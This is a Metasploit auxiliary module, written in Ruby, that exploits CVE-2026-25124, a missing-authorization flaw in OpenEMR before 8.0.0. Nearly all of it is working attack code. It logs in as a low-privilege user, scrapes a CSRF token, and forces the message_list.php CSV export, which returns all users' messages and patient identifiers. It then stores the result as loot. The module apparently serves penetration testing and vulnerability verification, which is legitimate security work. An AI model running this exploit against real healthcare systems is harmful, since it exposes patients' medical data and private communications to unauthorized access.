##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Export Missing Authorization',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-862) in OpenEMR prior to 8.0.0.
          interface/reports/message_list.php runs its message-list queries (all users'
          messages and patient identifiers) with no permission check; only a CSRF token
          gates it. A low-privilege user can export the full message list via
          form_csvexport=true, disclosing other users' messages and patient data.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25124']
        ],
        'DisclosureDate' => 'Feb 25, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username (low-privilege)', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  # Perform the two-phase OpenEMR login, relying on the HttpClient cookie jar
  # (keep_cookies => true) to persist the PHP session across requests, exactly
  # like a requests.Session in the reference PoC.
  def do_login
    # Phase 0: GET the login screen to seed the PHP session cookie.
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'keep_cookies' => true,
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    # Phase 1: POST the login credentials.
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'keep_cookies' => true,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response to the login POST.')
      return false
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    # Detect authentication failure by markers, not by status code.
    if location.include?('login_screen.php') || body.include?('login_screen.php') || body.include?('error=1') || location.include?('error=1')
      print_error('Login failed (redirected back to login screen).')
      return false
    end

    # Phase 2 (OpenEMR 7.0.3+): finalize the session by following the
    # token_main redirect (if present).
    if location.include?('token_main') || location =~ %r{main\.php}i
      finalize_uri = location
      if finalize_uri =~ %r{^https?://}i
        begin
          finalize_uri = URI(finalize_uri).request_uri
        rescue StandardError
          # fall through, use as-is
        end
      end

      send_request_cgi(
        'method' => 'GET',
        'uri' => finalize_uri,
        'keep_cookies' => true
      )
    end

    true
  end

  # Fetch and regex-extract a csrf_token_form, handling both attribute orders.
  def fetch_csrf_token
    # Prefer the dynamic finder as the token source.
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'keep_cookies' => true,
      'vars_get' => { 'site' => datastore['SITE'] }
    )

    token = extract_csrf(res) if res

    # Fall back to the vulnerable endpoint's own GET form.
    if token.nil?
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
        'keep_cookies' => true,
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      token = extract_csrf(res) if res
    end

    token
  end

  def extract_csrf(res)
    return nil unless res

    body = res.body.to_s
    if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/
      return Regexp.last_match(1)
    elsif body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/
      return Regexp.last_match(1)
    end

    nil
  end

  def run
    unless do_login
      print_error('Unable to establish an authenticated OpenEMR session.')
      return
    end
    print_status('Authenticated session established.')

    token = fetch_csrf_token
    unless token
      print_error('Failed to obtain a csrf_token_form.')
      return
    end
    print_status("Obtained CSRF token: #{token}")

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'keep_cookies' => true,
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => {
        'csrf_token_form' => token,
        'form_refresh' => 'true',
        'form_csvexport' => 'true',
        'form_from_date' => '2000-01-01',
        'form_to_date' => '2100-12-31'
      }
    )

    unless res
      print_error('No response to the message-list export request.')
      return
    end

    body = res.body.to_s

    fail_markers = ['login_screen.php', 'not authorized', 'Access denied', 'csrfNotVerified', 'Site ID is missing', 'session timeout']
    hit = fail_markers.find { |m| body.include?(m) }
    if hit
      print_error("Exploit attempt failed (response contained '#{hit}').")
      return
    end

    unless body.include?('AMNDRLEAKx7')
      print_error('Confirmation marker not present; target does not appear vulnerable.')
      return
    end

    print_good('Vulnerable: message-list CSV export disclosed data without authorization.')
    print_good("Leaked marker 'AMNDRLEAKx7' found in exported message list (disclosing another user's message / patient data).")

    path = store_loot(
      'openemr.message_list.csv',
      'text/csv',
      datastore['RHOST'],
      body,
      'message_list_export.csv',
      'OpenEMR CVE-2026-25124 message list CSV export'
    )
    print_good("Disclosed data saved to: #{path}")

    report_vuln(
      host: rhost,
      port: rport,
      proto: 'tcp',
      name: 'OpenEMR Message List Report Export Missing Authorization',
      refs: references,
      info: 'CVE-2026-25124 - message_list.php CSV export disclosed data without authorization check'
    )
  end
end
